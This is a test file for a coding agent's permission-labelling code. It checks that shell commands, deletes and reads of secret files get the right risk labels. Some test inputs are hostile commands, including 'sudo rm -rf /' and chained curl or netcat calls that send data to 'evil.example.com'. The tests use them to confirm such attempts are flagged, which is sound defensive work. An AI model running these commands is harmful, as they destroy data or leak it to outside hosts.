import { describe, expect, test } from "bun:test"
import { categorize, describePermission } from "./permission-description"

const command = (resources: string[]) => ({ action: "shell", resources })

describe("permission description", () => {
  test("categorizes the command by the most consequential thing it does", () => {
    expect(categorize(["git status --porcelain"])).toBe("default")
    expect(categorize(["git reset --hard"])).toBe("history")
    expect(categorize(["git push origin dev"])).toBe("push")
    expect(categorize(["npm publish"])).toBe("push")
    expect(categorize(["docker compose up -d"])).toBe("deploy")
    expect(categorize(["rm -rf build"])).toBe("destructive")
    expect(categorize(["curl https://example.com"])).toBe("network")
    expect(categorize(["bun install"])).toBe("install")
    expect(categorize(["sudo rm -rf /"])).toBe("privileged")
    expect(categorize(["docker compose config"])).toBe("secrets")
    expect(categorize(["gh release create v1"])).toBe("push")
  })

  test("keeps a command that only talks to this machine out of the internet framing", () => {
    expect(
      categorize([
        `curl -s -o /dev/null -w '%{http_code}\\n' -H "Authorization: $A" "http://127.0.0.1:4097$p"`,
      ]),
    ).toBe("default")
    expect(categorize(["curl http://localhost:4444/"])).toBe("default")
    expect(categorize(["curl 'http://[::1]:8080/health'"])).toBe("default")
    expect(categorize(["wget -qO- 127.0.0.1:4097/api"])).toBe("default")
    // The whole command matters, not just the first host it happens to mention.
    expect(categorize(["curl http://127.0.0.1:4097/ && echo done"])).toBe("default")
  })

  test("keeps the internet framing when any target leaves this machine or is unreadable", () => {
    expect(categorize(["curl https://example.com"])).toBe("network")
    expect(categorize(["curl http://127.0.0.1:4097/ http://example.com/"])).toBe("network")
    expect(categorize(["curl http://127.0.0.1:4097/ && curl https://example.com/"])).toBe("network")
    expect(categorize(["curl http://10.0.0.5:8080/"])).toBe("network")
    expect(categorize(['curl "$HEALTH_URL"'])).toBe("network")
    expect(categorize(["curl -H 'Authorization: x' \"http://127.0.0.1:4097$p\""])).toBe("default")
    expect(categorize(["curl \"http://127.0.0.1:4097$p\""])).toBe("default")
    expect(categorize(["ssh build-host"])).toBe("network")
  })

  test("keeps the internet framing when a chained statement reaches a host it cannot read", () => {
    // One readable loopback target must not excuse the rest of the chain: these describe work that
    // leaves this machine, and the label is the only signal the prompt shows.
    expect(categorize(["curl http://127.0.0.1:4097/ ; curl evil.example.com/steal"])).toBe("network")
    expect(categorize(["wget -qO- 127.0.0.1:4097/api && curl evil.example.com"])).toBe("network")
    expect(categorize(["curl -s 127.0.0.1:4097/ | nc evil.example.com 80"])).toBe("network")
    expect(categorize(["curl http://127.0.0.1:4097/ ; ssh build-host uptime"])).toBe("network")
    // The shell tool sends one resource per statement, so the joined form is what a real batched ask
    // looks like.
    expect(categorize(["curl http://127.0.0.1:4097/health", "curl example.com/steal"])).toBe("network")
    expect(categorize(["curl http://127.0.0.1:4097/health", "curl 127.0.0.1:4098/ready"])).toBe("default")
  })

  test("keeps ordinary work ordinary and names the consequence only when it matters", () => {
    expect(describePermission(command(["git status"]), "build")).toEqual({
      summary: "permission.summary.shell.default",
      consequence: undefined,
      risk: "medium",
      target: undefined,
    })
    expect(describePermission(command(["rm -rf build"]), "build")).toMatchObject({
      summary: "permission.summary.shell.destructive",
      consequence: "permission.consequence.destructive",
    })
  })

  test("describes code execution as using the agent's tools", () => {
    expect(describePermission({ action: "execute", resources: [] }, "build")).toEqual({
      summary: "permission.summary.execute",
      consequence: "permission.consequence.execute",
      risk: "medium",
    })
  })

  test("treats secret files differently from ordinary files", () => {
    expect(describePermission({ action: "read", resources: [".env"] }, "build")).toMatchObject({
      summary: "permission.summary.readSecret",
      consequence: "permission.consequence.secret",
    })
    expect(describePermission({ action: "read", resources: [".env.example"] }, "build")).toEqual({
      summary: "permission.summary.read",
      consequence: undefined,
      risk: "low",
    })
    // The policy asks on `*.env`, not only on a file named `.env`. A credential file whose name
    // merely ends in `.env` must not be painted green while the policy treats it as red.
    expect(describePermission({ action: "read", resources: ["secrets.enc.env"] }, "build")).toMatchObject({
      summary: "permission.summary.readSecret",
      consequence: "permission.consequence.secret",
      risk: "high",
    })
    expect(describePermission({ action: "read", resources: ["/config/workspace/.secrets"] }, "build").risk).toBe(
      "high",
    )
    expect(describePermission({ action: "read", resources: ["secrets.enc.env.example"] }, "build")).toEqual({
      summary: "permission.summary.read",
      consequence: undefined,
      risk: "low",
    })
  })

  test("takes the label from the rule the engine recorded, not the path text", () => {
    expect(
      describePermission(
        {
          action: "read",
          resources: [".env"],
          cause: "rule",
          rule: { action: "read", resource: "*.env", effect: "ask" },
        },
        "build",
      ),
    ).toEqual({
      summary: "permission.summary.readSecret",
      consequence: "permission.consequence.secret",
      risk: "high",
    })
    expect(
      describePermission(
        {
          action: "read",
          resources: [".secrets/credentials.yaml"],
          cause: "rule",
          rule: { action: "read", resource: ".secrets/*", effect: "ask" },
        },
        "build",
      ),
    ).toMatchObject({ summary: "permission.summary.readSecret", risk: "high" })
    // A path whose name carries no credential signal is still high when the policy's rule asked:
    // the rule is what the person is approving, so the label must not depend on the name.
    expect(
      describePermission(
        {
          action: "read",
          resources: ["notes.txt"],
          cause: "rule",
          rule: { action: "read", resource: "*.txt", effect: "ask" },
        },
        "build",
      ).risk,
    ).toBe("high")
    expect(
      describePermission(
        {
          action: "edit",
          resources: [".env"],
          cause: "rule",
          rule: { action: "edit", resource: "*.env", effect: "ask" },
        },
        "build",
      ).risk,
    ).toBe("high")
    // An ordinary read is low, and a request with no matched rule falls back to the categoriser.
    expect(describePermission({ action: "read", resources: ["src/index.ts"], cause: "default" }, "build").risk).toBe(
      "low",
    )
    // A universal ask gates every path, so it is not evidence the path is a credential; an ordinary
    // file under it stays low, while the fallback still recognises `.env`.
    expect(
      describePermission(
        {
          action: "read",
          resources: ["src/index.ts"],
          cause: "rule",
          rule: { action: "read", resource: "*", effect: "ask" },
        },
        "build",
      ).risk,
    ).toBe("low")
    expect(
      describePermission(
        {
          action: "read",
          resources: [".env"],
          cause: "rule",
          rule: { action: "read", resource: "*", effect: "ask" },
        },
        "build",
      ).risk,
    ).toBe("high")
    // A plugin turned this into an ask; its rule did not, so do not paint an ordinary read as a secret.
    expect(
      describePermission(
        {
          action: "read",
          resources: ["src/index.ts"],
          cause: "plugin",
          rule: { action: "read", resource: "*", effect: "ask" },
        },
        "build",
      ).risk,
    ).toBe("low")
  })

  test("names a delete destructive even when it carries a rule", () => {
    expect(
      describePermission(
        {
          action: "delete",
          resources: ["/tmp/opencode/x"],
          cause: "rule",
          rule: { action: "delete", resource: "/tmp/*", effect: "ask" },
        },
        "build",
      ),
    ).toEqual({
      summary: "permission.summary.shell.destructive",
      consequence: "permission.consequence.destructive",
      risk: "high",
    })
  })

  test("names a delete as destructive", () => {
    expect(describePermission({ action: "delete", resources: ["/tmp/opencode/x"] }, "build")).toEqual({
      summary: "permission.summary.shell.destructive",
      consequence: "permission.consequence.destructive",
      risk: "high",
    })
  })

  test("bands the request by how hard it is to undo", () => {
    // Low is a read of an ordinary file; medium writes, leaves the project, or is a command the categoriser
    // does not recognise; high is hard to undo or widens the agent's power.
    expect(describePermission({ action: "read", resources: ["src/index.ts"] }, "build").risk).toBe("low")
    expect(describePermission({ action: "grep", resources: [] }, "build").risk).toBe("low")
    expect(describePermission({ action: "edit", resources: ["src/index.ts"] }, "build").risk).toBe("medium")
    expect(describePermission({ action: "external_directory", resources: ["/elsewhere/*"] }, "build").risk).toBe(
      "medium",
    )
    expect(describePermission({ action: "webfetch", resources: ["https://example.com"] }, "build").risk).toBe("medium")
    expect(describePermission(command(["git push origin dev"]), "build").risk).toBe("high")
    expect(describePermission(command(["rm -rf build"]), "build").risk).toBe("high")
    expect(describePermission(command(["sudo apt-get install curl"]), "build").risk).toBe("high")
    expect(describePermission(command(["git reset --hard"]), "build").risk).toBe("high")
    expect(describePermission({ action: "read", resources: [".env"] }, "build").risk).toBe("high")
    expect(describePermission({ action: "edit", resources: [".env"] }, "build").risk).toBe("high")
    // A shell command that asked is never assumed harmless: unclassified work reads as medium until the
    // category says otherwise.
    expect(describePermission(command(["git status"]), "build").risk).toBe("medium")
  })

  test("routes work to the agent that owns it", () => {
    expect(describePermission({ action: "edit", resources: ["src/index.ts"] }, "plan").target).toEqual({
      agent: "build",
      reason: "permission.route.build",
    })
    expect(describePermission({ action: "webfetch", resources: ["https://example.com"] }, "build").target).toEqual({
      agent: "plan",
      reason: "permission.route.plan",
    })
  })

  test("does not route work the current agent should do itself", () => {
    // Build promotes its own work; there is no separate boss agent to hand pushes and deploys to.
    expect(describePermission(command(["git push origin dev"]), "build").target).toBeUndefined()
    expect(describePermission(command(["docker compose up -d"]), "build").target).toBeUndefined()
    expect(describePermission({ action: "edit", resources: ["src/index.ts"] }, "build").target).toBeUndefined()
    expect(describePermission({ action: "webfetch", resources: ["https://example.com"] }, "plan").target).toBeUndefined()
  })
})
